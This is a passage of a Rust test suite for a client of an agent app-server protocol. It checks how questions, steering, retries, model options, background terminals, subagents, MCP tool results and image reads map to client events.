        actor.line_s(r#"{"method":"item/completed","params":{"threadId":"thread-1","turnId":"turn-1","item":{"type":"agentMessage","id":"call_q","text":"Which DB?\n- Postgres\n- SQLite","phase":"final_answer","delivery":"async","questions":[{"title":"Which DB?","options":["Postgres","SQLite"]},{"title":"  ","options":null}]}}}"#).await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::ItemCompleted(ThreadItem { content: ItemContent::ToolCall { name, input, .. }, .. }) if name == "request_user_input_async" && input["questions"][0]["title"] == "Which DB?");
        let (request_id, parent_item_id, questions, delivery) = extract_ev!(events.try_recv().unwrap(), AgentEvent::UserInputRequested { request_id, parent_item_id, questions, delivery } => (request_id, parent_item_id, questions, delivery));
        assert_eq!(
            (
                request_id.as_str(),
                parent_item_id,
                delivery,
                questions.len(),
                questions[0].id.as_str(),
                questions[0].question.as_str()
            ),
            (
                "call_q",
                None,
                UserInputDelivery::Async,
                1,
                r#"["request_user_input_async","call_q",0]"#,
                "Which DB?"
            )
        );
        assert_eq!(
            questions[0]
                .options
                .iter()
                .map(|o| o.label.as_str())
                .collect::<Vec<_>>(),
            ["Postgres", "SQLite"]
        );

        actor
            .respond_input("call_q", json!({ &questions[0].id: "SQLite" }))
            .await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::SteerRequested { request_id, text, .. } if request_id == "codex-question-reply-call_q" && text == "> Which DB?\n\nSQLite");
        assert_ev!(events.try_recv().unwrap(), AgentEvent::UserInputResolved { request_id, .. } if request_id == "call_q");
        let req = sent(&mut actor).await;
        let envelope = "<send_user_message_question_reply>\n[{\"answer\":\"SQLite\",\"question\":\"Which DB?\",\"questionItemId\":\"[\\\"request_user_input_async\\\",\\\"call_q\\\",0]\"}]\n</send_user_message_question_reply>";
        assert_eq!(
            (
                req["method"].as_str(),
                req["params"]["expectedTurnId"].as_str(),
                req["params"]["input"][0]["text"].as_str()
            ),
            (Some("turn/steer"), Some("turn-1"), Some(envelope))
        );

        actor
            .line(json!({"id": req["id"].as_i64().unwrap(), "result": {"turnId": "turn-1"}}))
            .await;
        actor.line(json!({"method":"item/completed","params":{"threadId":"thread-1","item":{"type":"userMessage","id":"u1","content":[{"type":"text","text":envelope}]}}})).await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::SteerAccepted { request_id } if request_id == "codex-question-reply-call_q");

        actor.line_s(r#"{"method":"item/completed","params":{"threadId":"thread-1","item":{"type":"agentMessage","id":"call_r","text":"Later?","questions":[{"title":"Later?"}]}}}"#).await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::ItemCompleted(_));
        assert_ev!(events.try_recv().unwrap(), AgentEvent::UserInputRequested { request_id, .. } if request_id == "call_r");
        actor.turn_completed("turn-1").await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::UserInputResolved { request_id, answers } if request_id == "call_r" && answers.is_empty());
        assert_ev!(events.try_recv().unwrap(), AgentEvent::TurnCompleted { .. });
        assert_ev!(
            events.try_recv().unwrap(),
            AgentEvent::TurnCheckpoint { .. }
        );
        actor
            .respond_input(
                "call_r",
                j(r#"{"[\"request_user_input_async\",\"call_r\",0]":"yes"}"#),
            )
            .await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::Warning { .. });
        assert!(events.try_recv().is_err());
    });
}

#[test]
fn steer_acceptance_waits_for_consumed_echo_and_rejects_after_turn_end() {
    with_actor(async |mut actor, events| {
        actor.turn_started("turn-1").await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::TurnStarted { .. });
        actor.steer("steer-ok", "redirect").await;
        let id = sent(&mut actor).await["id"].as_i64().unwrap();
        actor
            .line(json!({"id": id, "result": {"turnId": "turn-1"}}))
            .await;
        assert!(events.try_recv().is_err());

        let user_echo = |id: &str, text: &str| json!({"threadId":"thread-1","item":{"type":"userMessage","id":id,"content":[{"type":"text","text":text}]}});
        actor
            .notify("item/started", user_echo("u0", "original prompt"))
            .await;
        assert!(events.try_recv().is_err());
        for method in ["item/started", "item/completed"] {
            actor.notify(method, user_echo("u1", "redirect")).await;
        }
        assert_ev!(events.try_recv().unwrap(), AgentEvent::SteerAccepted { request_id } if request_id == "steer-ok");
        assert!(events.try_recv().is_err());

        actor.steer("steer-error", "do not accept").await;
        let id = sent(&mut actor).await["id"].as_i64().unwrap();
        actor
            .line(json!({"id": id, "error": {"code": -32000, "message": "rejected"}}))
            .await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::SteerRejected { request_id } if request_id == "steer-error");
        actor
            .notify("item/completed", user_echo("u2", "do not accept"))
            .await;
        assert!(events.try_recv().is_err());

        actor.turn_completed("turn-1").await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::TurnCompleted { .. });
        assert_ev!(
            events.try_recv().unwrap(),
            AgentEvent::TurnCheckpoint { .. }
        );
        actor.steer("steer-late", "late").await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::SteerRejected { request_id } if request_id == "steer-late");
        assert!(written(&mut actor).await.is_empty());
    });
}

#[test]
fn rejected_turn_start_synthesizes_failed_completion() {
    with_actor(async |mut actor, events| {
        actor.send_turn(7, "hello").await;
        assert_ev!(
            events.try_recv().unwrap(),
            AgentEvent::TurnAccepted { delivery_id: 7 }
        );
        let id = sent(&mut actor).await["id"].as_i64().unwrap();
        actor
            .line(json!({"id": id, "error": {"code": -32000, "message": "model overloaded"}}))
            .await;
        assert_ev!(
            events.try_recv().unwrap(),
            AgentEvent::Error { fatal: false, .. }
        );
        assert_ev!(
            events.try_recv().unwrap(),
            AgentEvent::TurnCompleted {
                status: TurnStatus::Failed,
                ..
            }
        );

        actor.send_turn(8, "again").await;
        let _ = events.try_recv().unwrap();
        let id = sent(&mut actor).await["id"].as_i64().unwrap();
        actor.turn_started("turn-live").await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::TurnStarted { .. });
        actor
            .line(json!({"id": id, "error": {"code": -32000, "message": "late duplicate"}}))
            .await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::Error { .. });
        assert!(events.try_recv().is_err());
    });
}

fn select_opt(
    spec: &ModelSpec,
    index: usize,
) -> (&str, Option<&str>, crate::OptionRole, &[SelectOption]) {
    extract_ev!(&spec.options[index], OptionDescriptor::Select { id, options, default_value, role, .. } => (id, default_value.as_deref(), *role, options))
}

#[test]
fn maps_model_list_entries_skips_hidden_and_marks_tier_speeds() {
    assert!(
        map_model(
            &j(r#"{"model":"secret","displayName":"secret","hidden":true}"#),
            None
        )
        .is_none()
    );
    let spec = map_model(&j(r#"{"model":"gpt-5-codex","displayName":"gpt-5-codex","isDefault":true,"supportedReasoningEfforts":[{"reasoningEffort":"low","description":"fast"},{"reasoningEffort":"medium"},{"reasoningEffort":"xhigh"}],"defaultReasoningEffort":"medium","serviceTiers":[{"id":"flex","name":"Flex","description":"cheap"}],"defaultServiceTier":"flex"}"#), Some(&model_windows::ModelWindows { native: 272_000, largest: 872_000 })).unwrap();
    assert_eq!(
        (spec.id.as_str(), spec.is_default, spec.options.len()),
        ("gpt-5-codex", true, 3)
    );
    let (id, def, _, opts) = select_opt(&spec, 0);
    assert_eq!(
        (id, def, opts[0].description.as_deref()),
        ("reasoningEffort", Some("medium"), Some("fast"))
    );
    let (id, def, _, opts) = select_opt(&spec, 1);
    assert_eq!(
        (id, def, &*opts[0].value, &*opts[1].value, &*opts[1].label),
        ("serviceTier", Some("flex"), "default", "flex", "Flex")
    );
    let (id, def, _, opts) = select_opt(&spec, 2);
    assert_eq!(
        (id, def, &*opts[0].value, &*opts[1].label, opts.len()),
        ("contextWindow", Some("272k"), "272k", "872k", 2)
    );

    for (modalities, hears) in [
        (json!(["text", "image", "audio"]), true),
        (json!(["text", "image"]), false),
    ] {
        let listed = json!({"model": "gpt-x", "inputModalities": modalities});
        assert_eq!(map_model(&listed, None).unwrap().hears, hears);
    }

    let tiers = map_model(&j(r#"{"model":"gpt-x","displayName":"gpt-x","supportedReasoningEfforts":[],"serviceTiers":[{"id":"priority","name":"Fast","description":""},{"id":"flex","name":"Flex","description":""},{"id":"ultrafast","name":"Ultrafast","description":""}],"defaultServiceTier":null}"#), None).unwrap();
    assert_eq!(tiers.options.len(), 2);
    let (id, _, role, opts) = select_opt(&tiers, 0);
    assert_eq!((id, role), ("serviceTier", crate::OptionRole::Speed));
    assert_eq!(
        opts.iter()
            .map(|o| (o.value.as_str(), o.speed))
            .collect::<Vec<_>>(),
        [
            ("default", None),
            ("priority", Some(Speed::Fast)),
            ("flex", None),
            ("ultrafast", Some(Speed::Ultrafast))
        ]
    );
    let (id, def, _, opts) = select_opt(&tiers, 1);
    assert_eq!((id, opts.is_empty(), def), ("contextWindow", true, None));
    assert_eq!(thread_config(&[]), None);
    assert_eq!(
        thread_config(&[
            select("serviceTier", "flex"),
            select("contextWindow", "500k")
        ]),
        Some(json!({"model_context_window": 500_000}))
    );
}

#[test]
fn turn_input_carries_images_and_sounds_and_other_files_by_path() {
    let file = |media_type: &str, path: &str| Attachment {
        media_type: media_type.into(),
        data_base64: "AAAA".into(),
        source_path: Some(path.into()),
    };
    assert_eq!(
        user_input(
            "what is this?",
            &[
                file("image/png", "/up/a.png"),
                file("audio/wav", "/up/c.wav"),
                file("application/pdf", "/up/b.pdf")
            ]
        ),
        j(
            r#"[{"type":"text","text":"what is this?\n\n/up/b.pdf","text_elements":[]},{"type":"image","url":"data:image/png;base64,AAAA"},{"type":"localAudio","path":"/up/c.wav"}]"#
        )
    );
}

#[test]
fn skills_list_response_parses_to_provider_commands() {
    let cmds = parse_codex_skills(&j(
        r#"{"data":[{"cwd":"/tmp","skills":[{"name":"browser:control","description":"drive the browser","interface":{"displayName":"Browser"}},{"name":"","description":"dropped"}]},{"cwd":"/tmp","skills":[{"name":"browser:control","description":"dup dropped"}]}]}"#,
    ));
    assert_eq!(
        (
            cmds.len(),
            cmds[0].name.as_str(),
            cmds[0].kind,
            cmds[0].description.as_deref()
        ),
        (
            1,
            "browser:control",
            ProviderCommandKind::Skill,
            Some("drive the browser")
        )
    );
}

#[cfg(unix)]
#[test]
fn startup_failure_reports_exit_status_and_stderr_tail() {
    let msg = smol::block_on(list_models(
        Some(PathBuf::from("/bin/cat")),
        LaunchEnv {
            env: vec![("LC_ALL".into(), "C".into())],
            home: None,
        },
        false,
        &Default::default(),
    ))
    .unwrap_err()
    .to_string();
    assert!(
        msg.contains("cat: app-server: No such file or directory")
            && msg.contains("exit status: 1"),
        "{msg}"
    );
}

#[test]
fn a_side_question_samples_the_latest_turn_even_while_it_runs() {
    with_actor(async |mut actor, events| {
        let (reply, answer) = smol::channel::bounded(1);
        actor
            .cmd(SessionCommand::AskSideQuestion {
                question: "Which command is running?".into(),
                reply,
            })
            .await;
        let turns = sent(&mut actor).await;
        assert_eq!(turns["method"], "thread/turns/list");
        assert_eq!(
            turns["params"],
            j(
                r#"{"threadId":"thread-1","limit":1,"sortDirection":"desc","itemsView":"notLoaded"}"#
            )
        );
        actor
            .line(json!({"id": turns["id"], "result": j(r#"{"data":[{"metadata":null,"id":"turn-7","clientTurnId":null,"rootTurnId":null,"items":[],"itemsView":"notLoaded","status":"inProgress","error":null,"startedAt":1767225600,"completedAt":null,"durationMs":null}],"nextCursor":"c-1","backwardsCursor":"c-0"}"#)}))
            .await;
        let sample = sent(&mut actor).await;
        assert_eq!(sample["method"], "thread/sample");
        assert_eq!(
            sample["params"],
            j(
                r#"{"threadId":"thread-1","expectedTurnId":"turn-7","allowInProgressTurn":true,"prompt":"Which command is running?"}"#
            )
        );
        actor
            .line(json!({"id": sample["id"], "result": j(r#"{"sourceTurnId":"turn-7","responseId":"resp-1","text":null,"inputTokens":16834,"cachedInputTokens":15232,"outputTokens":12}"#)}))
            .await;
        assert_eq!(
            answer.try_recv().unwrap(),
            Ok(crate::SideAnswer {
                text: None,
                instructions: None,
            })
        );
        assert!(events.try_recv().is_err());
    });
}

#[test]
fn notification_mappers_and_usage_read_preserve_wire_contracts() {
    with_actor(async |mut actor, events| {
        let (reply, answer) = smol::channel::bounded(1);
        actor.cmd(SessionCommand::ReadAccountUsage { reply }).await;
        let req = sent(&mut actor).await;
        assert_eq!(req["method"], "account/rateLimits/read");
        let usage = j(r#"{"rateLimits":{"planType":"pro"}}"#);
        actor.line(json!({"id": req["id"], "result": usage})).await;
        assert_eq!(answer.try_recv().unwrap().unwrap(), usage);

        actor.notify_s("model/rerouted", r#"{"threadId":"thread-1","turnId":"turn-1","fromModel":"gpt-5.5","toModel":"gpt-5.4","reason":"highRiskCyberActivity"}"#).await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::ServedModel { model, from, reason } if model == "gpt-5.4" && from.as_deref() == Some("gpt-5.5") && reason.as_deref() == Some("highRiskCyberActivity"));

        actor.notify_s("turn/diff/updated", r#"{"threadId":"thread-1","turnId":"turn-9","diff":"diff --git a/src/lib.rs b/src/lib.rs\n--- a/src/lib.rs\n+++ b/src/lib.rs\n@@ -1 +1 @@\n-old\n+new\n"}"#).await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::TurnChangesUpdated { turn_id, completeness: ChangeCompleteness::Exact, changes } if turn_id == "turn-9" && changes.len() == 1 && changes[0].path == "src/lib.rs" && changes[0].kind == FileChangeKind::Modify);

        let root_act = json!({"threadId":"thread-1","turnId":"turn-1","item":{"type":"subAgentActivity","id":"act-root","agentThreadId":actor.thread_id,"agentPath":"/root","kind":"interacted"}});
        actor.notify("item/started", root_act.clone()).await;
        actor.notify("item/completed", root_act).await;

        actor.line_s(r#"{"id":85,"method":"mcpServer/elicitation/request","params":{"serverName":"opaque","threadId":"thread-1","mode":"openai/form","message":"Unsupported","requestedSchema":{"anything":true}}}"#).await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::Warning { message } if message.contains("opaque") && message.contains("openai/form"));
        let resp = sent(&mut actor).await;
        assert!(
            (resp["result"]["action"] == "decline")
                && resp.get("result").is_some()
                && resp.get("error").is_none()
                && !resp.to_string().contains("-32601")
        );
        assert!(events.try_recv().is_err());
    });
}

#[test]
fn the_lines_typed_into_a_command_are_part_of_it() {
    with_actor(async |mut actor, events| {
        let item = |status: &str| json!({"threadId":"thread-1","turnId":"T1","item":{"type":"commandExecution","id":"call_repl","command":"python3 -i","cwd":"/work/example","processId":"7","status":status,"commandActions":[],"aggregatedOutput":null,"exitCode":null,"durationMs":null}});
        actor.notify("item/started", item("inProgress")).await;
        while events.try_recv().is_ok() {}
        for stdin in [
            "print(1)\n",
            "prx\u{7f}int(2",
            ")\nimport os\u{3}",
            "\nexit()\n",
        ] {
            actor.notify("item/commandExecution/terminalInteraction", json!({"threadId":"thread-1","turnId":"T1","itemId":"call_repl","processId":"7","stdin":stdin})).await;
        }
        actor.notify("item/completed", item("completed")).await;
        let last = std::iter::from_fn(|| events.try_recv().ok())
            .last()
            .unwrap();
        let input = extract_ev!(last, AgentEvent::ItemCompleted(ThreadItem { content: ItemContent::CommandExecution { input, .. }, .. }) => input);
        assert_eq!(input, ["print(1)", "print(2)", "exit()"]);
    });
}

#[test]
fn background_terminals_are_listed_read_again_and_stopped() {
    with_actor(async |mut actor, events| {
        let answer = async |actor: &mut TestActor, req: &Value, res: &str| {
            actor.line(json!({"id": req["id"], "result": j(res)})).await;
        };
        actor
            .notify_s(
                "turn/completed",
                r#"{"threadId":"thread-1","turn":{"id":"T1","status":"completed"}}"#,
            )
            .await;
        while events.try_recv().is_ok() {}
        actor.wake().await.unwrap();
        let list = sent(&mut actor).await;
        assert_eq!(
            (&list["method"], &list["params"]),
            (
                &json!("thread/backgroundTerminals/list"),
                &j(r#"{"threadId":"thread-1"}"#)
            )
        );
        let running = r#"{"data":[{"itemId":"call_1","processId":"98412","command":"sleep 40","cwd":"/tmp/project","osPid":null,"cpuPercent":null,"rssKb":null}],"nextCursor":null}"#;
        answer(&mut actor, &list, running).await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::ItemBackgrounded { item_id, parent_item_id: None } if item_id == "call_1");
        let tasks = extract_ev!(events.try_recv().unwrap(), AgentEvent::BackgroundTaskList { tasks } => tasks);
        assert_eq!(
            (
                tasks[0].id.as_str(),
                tasks[0].name.as_str(),
                tasks[0].item_id.as_deref()
            ),
            ("98412", "sleep 40", Some("call_1"))
        );
        assert_ev!(
            events.try_recv().unwrap(),
            AgentEvent::BackgroundTasksChanged { count: 1 }
        );

        actor.wake().await.unwrap();
        let again = sent(&mut actor).await;
        answer(&mut actor, &again, running).await;
        assert!(events.try_recv().is_err());

        actor
            .cmd(SessionCommand::StopBackgroundTask {
                task_id: Some("98412".into()),
            })
            .await;
        let terminate = sent(&mut actor).await;
        assert_eq!(
            (&terminate["method"], &terminate["params"]),
            (
                &json!("thread/backgroundTerminals/terminate"),
                &j(r#"{"threadId":"thread-1","processId":"98412"}"#)
            )
        );
        answer(&mut actor, &terminate, r#"{"terminated":true}"#).await;
        let list = sent(&mut actor).await;
        assert_eq!(list["method"], "thread/backgroundTerminals/list");
        answer(&mut actor, &list, r#"{"data":[],"nextCursor":null}"#).await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::BackgroundTaskList { tasks } if tasks.is_empty());
        assert_ev!(
            events.try_recv().unwrap(),
            AgentEvent::BackgroundTasksChanged { count: 0 }
        );

        actor
            .cmd(SessionCommand::StopBackgroundTask { task_id: None })
            .await;
        let clean = sent(&mut actor).await;
        assert_eq!(
            (&clean["method"], &clean["params"]),
            (
                &json!("thread/backgroundTerminals/clean"),
                &j(r#"{"threadId":"thread-1"}"#)
            )
        );
        actor
            .line(
                json!({"id": clean["id"], "error": {"code": -32600, "message": "no such thread"}}),
            )
            .await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::Error { message, fatal: false } if message.contains("thread/backgroundTerminals/clean") && message.contains("no such thread"));
        assert_eq!(
            sent(&mut actor).await["method"],
            "thread/backgroundTerminals/list"
        );
    });
}

#[test]
fn a_new_model_and_effort_go_out_with_the_next_turn() {
    with_actor(async |mut actor, events| {
        actor
            .cmd(SessionCommand::ApplySettings {
                model: Some("gpt-5.5".into()),
                option_selections: vec![
                    select("reasoningEffort", "high"),
                    select("serviceTier", "fast"),
                ],
            })
            .await;
        assert_ev!(
            events.try_recv().unwrap(),
            AgentEvent::SettingsApplied { applied: true }
        );
        let params = actor.build_turn_params("next", None, &[]);
        assert_eq!(
            (
                &params["collaborationMode"]["settings"]["model"],
                &params["effort"],
                &params["serviceTier"]
            ),
            (&json!("gpt-5.5"), &json!("high"), &json!("fast"))
        );

        actor
            .cmd(SessionCommand::ApplySettings {
                model: Some("gpt-5.4".into()),
                option_selections: vec![select("contextWindow", "272k")],
            })
            .await;
        assert_ev!(
            events.try_recv().unwrap(),
            AgentEvent::SettingsApplied { applied: false }
        );
        assert_eq!(
            actor.build_turn_params("next", None, &[])["collaborationMode"]["settings"]["model"],
            "gpt-5.5"
        );
    });
}

#[test]
fn capacity_failure_retry_and_cancellation() {
    with_actor(async |mut actor, events| {
        actor.turn_started("overloaded").await;
        actor.notify_s("turn/completed", r#"{"threadId":"thread-1","turn":{"id":"overloaded","rootTurnId":null,"items":[],"itemsView":"summary","status":"failed","error":{"message":"Selected model is at capacity.","codexErrorInfo":"serverOverloaded","additionalDetails":null,"misalignment":null},"startedAt":1767225600,"completedAt":1767225601,"durationMs":1000}}"#).await;
        let offered: Vec<_> = std::iter::from_fn(|| events.try_recv().ok())
            .filter_map(|e| match e {
                AgentEvent::TurnRetry { retry } => Some(retry),
                _ => None,
            })
            .collect();
        assert_eq!(
            offered,
            [Some(crate::TurnRetry {
                turn_id: "overloaded".into(),
                retry_at: None
            })]
        );
        actor
            .cmd(SessionCommand::RetryTurn {
                turn_id: "overloaded".into(),
            })
            .await;
        let req = sent(&mut actor).await;
        assert_eq!(
            (
                &req["method"],
                &req["params"]["threadId"],
                &req["params"]["input"]
            ),
            (&json!("turn/start"), &json!("thread-1"), &json!([]))
        );
        actor
            .cmd(SessionCommand::RetryTurn {
                turn_id: "overloaded".into(),
            })
            .await;
        assert!(written(&mut actor).await.is_empty());
        actor
            .line(json!({"id": req["id"], "result": {"turn": {"id": "continued"}}}))
            .await;
        actor.cmd(SessionCommand::Interrupt).await;
        actor
            .notify_s(
                "turn/started",
                r#"{"threadId":"thread-1","turn":{"id":"continued"}}"#,
            )
            .await;
        assert_eq!(sent(&mut actor).await["method"], "turn/interrupt");

        let (mut actor, events) = test_actor();
        for error in [
            "usageLimitExceeded",
            "internalServerError",
            "serverOverloaded",
        ] {
            actor
                .notify(
                    "turn/started",
                    json!({"threadId":"thread-1","turn":{"id":error}}),
                )
                .await;
            actor.notify("turn/completed", json!({"threadId":"thread-1","turn":{"id":error,"status":"failed","error":{"message":"capacity","codexErrorInfo":error}}})).await;
            assert_eq!(
                std::iter::from_fn(|| events.try_recv().ok())
                    .filter(|e| matches!(e, AgentEvent::TurnRetry { retry: Some(_) }))
                    .count(),
                usize::from(error == "serverOverloaded")
            );
        }
        actor.cmd(SessionCommand::Interrupt).await;
        assert_ev!(
            events.try_recv().unwrap(),
            AgentEvent::TurnRetry { retry: None }
        );
        actor
            .cmd(SessionCommand::RetryTurn {
                turn_id: "serverOverloaded".into(),
            })
            .await;
        assert!(written(&mut actor).await.is_empty());
    });
}

#[test]
fn native_plan_items_and_notifications_stream_as_plans() {
    with_actor(async |mut actor, events| {
        actor.notify_s("item/started", r#"{"threadId":"thread-1","turnId":"turn-1","startedAtMs":1,"item":{"type":"plan","id":"native-plan","text":""}}"#).await;
        assert_ev!(
            events.try_recv().unwrap(),
            AgentEvent::ItemStarted(ThreadItem {
                content: ItemContent::Plan { .. },
                ..
            })
        );
        actor.notify_s("item/plan/delta", r##"{"threadId":"thread-1","turnId":"turn-1","itemId":"native-plan","delta":"# Native plan"}"##).await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::Delta { kind: DeltaKind::AssistantText, text, .. } if text == "# Native plan");
        actor.notify_s("item/completed", r##"{"threadId":"thread-1","turnId":"turn-1","completedAtMs":2,"item":{"type":"plan","id":"native-plan","text":"# Final native plan"}}"##).await;
        assert_ev!(events.try_recv().unwrap(), AgentEvent::ItemCompleted(ThreadItem { content: ItemContent::Plan { markdown }, .. }) if markdown == "# Final native plan");
        actor.notify_s("turn/plan/updated", r#"{"threadId":"thread-1","turnId":"turn-9","explanation":"  building  ","plan":[{"step":"explore","status":"completed"},{"step":"build","status":"inProgress"},{"step":"verify","status":"pending"}]}"#).await;
        let (turn_id, explanation, steps) = extract_ev!(events.try_recv().unwrap(), AgentEvent::PlanUpdated { turn_id, explanation, steps } => (turn_id, explanation, steps));
        assert_eq!(
            (turn_id.as_deref(), explanation.as_deref()),
            (Some("turn-9"), Some("building"))
        );
        assert_eq!(
            steps
                .iter()
                .map(|s| (s.step.as_str(), s.status))
                .collect::<Vec<_>>(),
            [
                ("explore", PlanStepStatus::Completed),
                ("build", PlanStepStatus::InProgress),
                ("verify", PlanStepStatus::Pending)
            ]
        );
    });
}

#[test]
fn subagent_interaction_preserves_completion_until_work_restarts() {
    with_actor(async |mut actor, events| {
        for (index, (kind, expected)) in [
            ("started", ItemStatus::InProgress),
            ("interacted", ItemStatus::InProgress),
            ("completed", ItemStatus::Completed),
            ("interacted", ItemStatus::Completed),
            ("started", ItemStatus::InProgress),
            ("interrupted", ItemStatus::Interrupted),
            ("interacted", ItemStatus::Interrupted),
        ]
        .into_iter()
        .enumerate()
        {
            actor.notify("item/completed", json!({"threadId":"thread-1","turnId":"turn-1","item":{"type":"subAgentActivity","id":format!("activity-{index}"),"agentThreadId":"child","agentPath":"/root/researcher","kind":kind}})).await;
            let item = match events.try_recv().unwrap() {
                AgentEvent::ItemUpdated(i) | AgentEvent::ItemCompleted(i) => i,
                other => panic!("{other:?}"),
            };
            assert_ev!(item.content, ItemContent::Subagent { status, .. } if *status == expected);
            assert!(events.try_recv().is_err());
        }
    });
}

#[test]
fn a_subagent_a_completed_turn_left_running_goes_on_in_the_background() {
    with_actor(async |mut actor, events| {
        for (id, child, kind) in [
            ("running", "child-a", "started"),
            ("done", "child-b", "started"),
            ("done-end", "child-b", "completed"),
        ] {
            actor.notify("item/completed", json!({"threadId":"thread-1","turnId":"turn-1","item":{"type":"subAgentActivity","id":id,"agentThreadId":child,"agentPath":"/root/reply_ok","kind":kind}})).await;
        }
        while events.try_recv().is_ok() {}
        for _ in 0..2 {
            actor
                .notify_s(
                    "turn/completed",
                    r#"{"threadId":"thread-1","turn":{"id":"turn-1","status":"completed"}}"#,
                )
                .await;
        }
        let backgrounded: Vec<_> = std::iter::from_fn(|| events.try_recv().ok())
            .filter_map(|e| match e {
                AgentEvent::ItemBackgrounded {
                    item_id,
                    parent_item_id,
                } => {
                    assert_eq!(parent_item_id, None);
                    Some(item_id)
                }
                _ => None,
            })
            .collect();
        assert_eq!(backgrounded, ["running"]);
    });
}

#[test]
fn subagent_labels_use_child_metadata_without_changing_lifecycle() {
    smol::block_on(async {
        for (kind, expected_status) in [
            ("started", ItemStatus::InProgress),
            ("completed", ItemStatus::Completed),
            ("interrupted", ItemStatus::Interrupted),
        ] {
            let (mut actor, events) = test_actor();
            actor
                .cmd(SessionCommand::ApplySettings {
                    model: Some("gpt-6-astra".into()),
                    option_selections: vec![select("reasoningEffort", "low")],
                })
                .await;
            assert_ev!(
                events.try_recv().unwrap(),
                AgentEvent::SettingsApplied { applied: true }
            );
            let activity = |k| json!({"threadId":"thread-1","turnId":"turn-1","item":{"type":"subAgentActivity","id":"spawn","agentThreadId":"child","agentPath":"/root/header_mouse","kind":k}});
            actor.notify("item/started", activity("started")).await;
            assert_ev!(
                events.try_recv().unwrap(),
                AgentEvent::ItemUpdated(ThreadItem {
                    content: ItemContent::Subagent {
                        model: None,
                        effort: None,
                        ..
                    },
                    ..
                })
            );
            let req = sent(&mut actor).await;
            assert_eq!(
                (&req["method"], &req["params"]),
                (
                    &json!("thread/read"),
                    &j(r#"{"threadId":"child","includeTurns":false}"#)
                )
            );
            if kind != "started" {
                actor.notify("item/completed", activity(kind)).await;
                while events.try_recv().is_ok() {}
            }
            actor.line(json!({"id": req["id"], "result": {"thread": {"id":"child","model":"gpt-5.6-sol","reasoningEffort":"high"}}})).await;
            let item = extract_ev!(events.try_recv().unwrap(), AgentEvent::ItemUpdated(i) => i);
            assert_eq!(
                (item.id.as_str(), item.parent_item_id.as_deref()),
                ("spawn", None)
            );
            assert_ev!(item.content, ItemContent::Subagent { model: Some(m), effort: Some(e), status, .. } if m == "gpt-5.6-sol" && e == "high" && *status == expected_status);
            assert!(events.try_recv().is_err());
            if kind == "started" {
                actor.notify("item/completed", activity("completed")).await;
                assert_ev!(events.try_recv().unwrap(), AgentEvent::ItemCompleted(ThreadItem { content: ItemContent::Subagent { model: Some(m), effort: Some(e), status: ItemStatus::Completed, .. }, .. }) if m == "gpt-5.6-sol" && e == "high");
                assert!(events.try_recv().is_err());
            }
        }
    });
}

#[test]
fn mcp_results_keep_their_text_and_move_images_into_image_reads() {
    with_actor(async |mut actor, events| {
        for line in include_str!("../../tests/fixtures/codex/mcp_tool_results.jsonl").lines() {
            actor.line_s(line).await;
        }
        let completed: Vec<_> = std::iter::from_fn(|| events.try_recv().ok())
            .filter_map(|e| match e {
                AgentEvent::ItemCompleted(ThreadItem {
                    content:
                        ItemContent::ToolCall {
                            name,
                            output,
                            image_reads,
                            status,
                            ..
                        },
                    ..
                }) => Some((
                    name,
                    output.unwrap(),
                    image_reads
                        .into_iter()
                        .map(|i| (i.media_type, i.data_base64.len()))
                        .collect::<Vec<_>>(),
                    status,
                )),
                _ => None,
            })
            .collect();
        assert_eq!(completed, [
            ("cua_repl/js".to_owned(), "The following is a diff from the previous accessibility tree for Window: \"\" with ~ and + representing changed and added elements, respectively. Removed elements are summarized by ID range.\nRemoved element IDs: 1-30\n+41 window Secondary Actions: Raise\nThe focused UI element is 41 window Secondary Actions: Raise".to_owned(), vec![("image/jpeg".to_owned(), 216)], ItemStatus::Completed),
            ("cua_repl/js".to_owned(), "Computer Use server error -10005: noWindowsAvailable".to_owned(), vec![], ItemStatus::Failed),
            ("codex_apps/github.search_installed_repositories_v2".to_owned(), "Action completed.\n{\"repositories\":[]}".to_owned(), vec![], ItemStatus::Completed),
        ]);
    });
}

#[test]
fn image_reads_preserve_each_file_version() {
    smol::block_on(async {
        use base64::Engine as _;
        let (mut actor, events) = test_actor();
        let dir = crate::test_support::TempDir::new("tcode-image-read");
        let path = dir.path().join("img.png");
        let mut received = Vec::new();
        for (id, bytes) in [("first", b"first image"), ("later", b"later image")] {
            smol::fs::write(&path, bytes).await.unwrap();
            actor
                .notify(
                    "item/completed",
                    json!({"threadId":"thread-1","item":{"type":"imageView","id":id,"path":path}}),
                )
                .await;
            let image = extract_ev!(events.try_recv().unwrap(), AgentEvent::ItemCompleted(ThreadItem { content: ItemContent::ImageRead { image, .. }, .. }) => image);
            received.push(image.unwrap());
        }
        smol::fs::remove_file(&path).await.unwrap();
        actor
            .notify(
                "item/completed",
                json!({"threadId":"thread-1","item":{"type":"imageView","id":"first","path":path}}),
            )
            .await;
        let image = extract_ev!(events.try_recv().unwrap(), AgentEvent::ItemCompleted(ThreadItem { content: ItemContent::ImageRead { image, .. }, .. }) => image);
        assert_eq!(image, Some(received[0].clone()));
        assert_eq!(
            base64::engine::general_purpose::STANDARD
                .decode(&received[0].data_base64)
                .unwrap(),
            b"first image"
        );
        assert_eq!(
            base64::engine::general_purpose::STANDARD
                .decode(&received[1].data_base64)
                .unwrap(),
            b"later image"
        );
    });
}

#[test]
fn a_login_shell_wrapper_is_stripped_from_commands_as_codex_shows_them() {
    for (reported, shown) in [
        (
            "/bin/zsh -lc 'sed -n 1,2p /etc/hosts'",
            "sed -n 1,2p /etc/hosts",
        ),
        (
